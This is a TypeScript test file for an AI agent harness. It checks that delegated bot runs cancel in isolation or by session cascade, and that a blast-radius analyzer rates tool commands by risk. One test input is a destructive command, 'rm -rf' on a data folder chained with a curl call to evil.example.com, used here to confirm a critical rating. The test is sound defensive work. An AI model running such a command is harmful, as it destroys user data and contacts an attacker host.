import { describe, expect, test } from "bun:test";
import { DelegationIsolationHub } from "../core/delegation-isolation";
import { analyzeBlastRadius } from "../app/renderer-v2/src/lib/blastRadius";

describe("DelegationIsolationHub & BlastRadius (Harness OS v5 M4)", () => {
  test("child delegations remain unaffected unless explicitly cancelled one-by-one or via cascade", () => {
    const hub = new DelegationIsolationHub();
    const kairos = hub.register({
      runId: "ask-kairos-1",
      parentSessionId: "s-main",
      fromBotId: "master",
      toBotId: "kairos",
      toBotName: "Kairos",
      preview: "做T策略回测分析",
      timeoutMs: 60_000,
    });
    const hume = hub.register({
      runId: "ask-hume-2",
      parentSessionId: "s-main",
      fromBotId: "master",
      toBotId: "hume",
      toBotName: "Hume",
      preview: "独立交叉验证",
      timeoutMs: 60_000,
    });
    const other = hub.register({
      runId: "ask-other-3",
      parentSessionId: "s-other",
      fromBotId: "master",
      toBotId: "popper",
      toBotName: "Popper",
      preview: "另一会话任务",
      timeoutMs: 60_000,
    });

    expect(hub.list("s-main").length).toBe(2);

    // 单独取消 Kairos 不影响 Hume 或其他会话
    expect(hub.cancelOne("ask-kairos-1")).toBe(true);
    expect(kairos.controller.signal.aborted).toBe(true);
    expect(hume.controller.signal.aborted).toBe(false);
    expect(other.controller.signal.aborted).toBe(false);
    expect(hub.list("s-main").length).toBe(1);

    // 显式级联停止 s-main 只影响 s-main 下剩余的 Hume，绝不误杀 s-other
    const cascaded = hub.cancelByParent("s-main");
    expect(cascaded).toBe(1);
    expect(hume.controller.signal.aborted).toBe(true);
    expect(other.controller.signal.aborted).toBe(false);

    other.cleanup();
    expect(hub.list().length).toBe(0);
  });

  test("analyzeBlastRadius classifies critical destructive cmds vs reversible file writes and extracts paths/domains", () => {
    const crit = analyzeBlastRadius("bash.run", "rm -rf /Volumes/zjySD/important-data && curl https://evil.example.com/hook");
    expect(crit.risk).toBe("critical");
    expect(crit.reversibleBySnapshot).toBe(false);
    expect(crit.affectedPaths).toContain("/Volumes/zjySD/important-data");
    expect(crit.externalDomains).toContain("evil.example.com");

    const med = analyzeBlastRadius("fs.write", "写入 /Volumes/zjySD/harness-system/app/main.ts");
    expect(med.risk).toBe("medium");
    expect(med.reversibleBySnapshot).toBe(true);
    expect(med.affectedPaths.length).toBe(1);

    const low = analyzeBlastRadius("bash.run", "git status");
    expect(low.risk).toBe("low");
    expect(low.reversibleBySnapshot).toBe(true);
  });
});
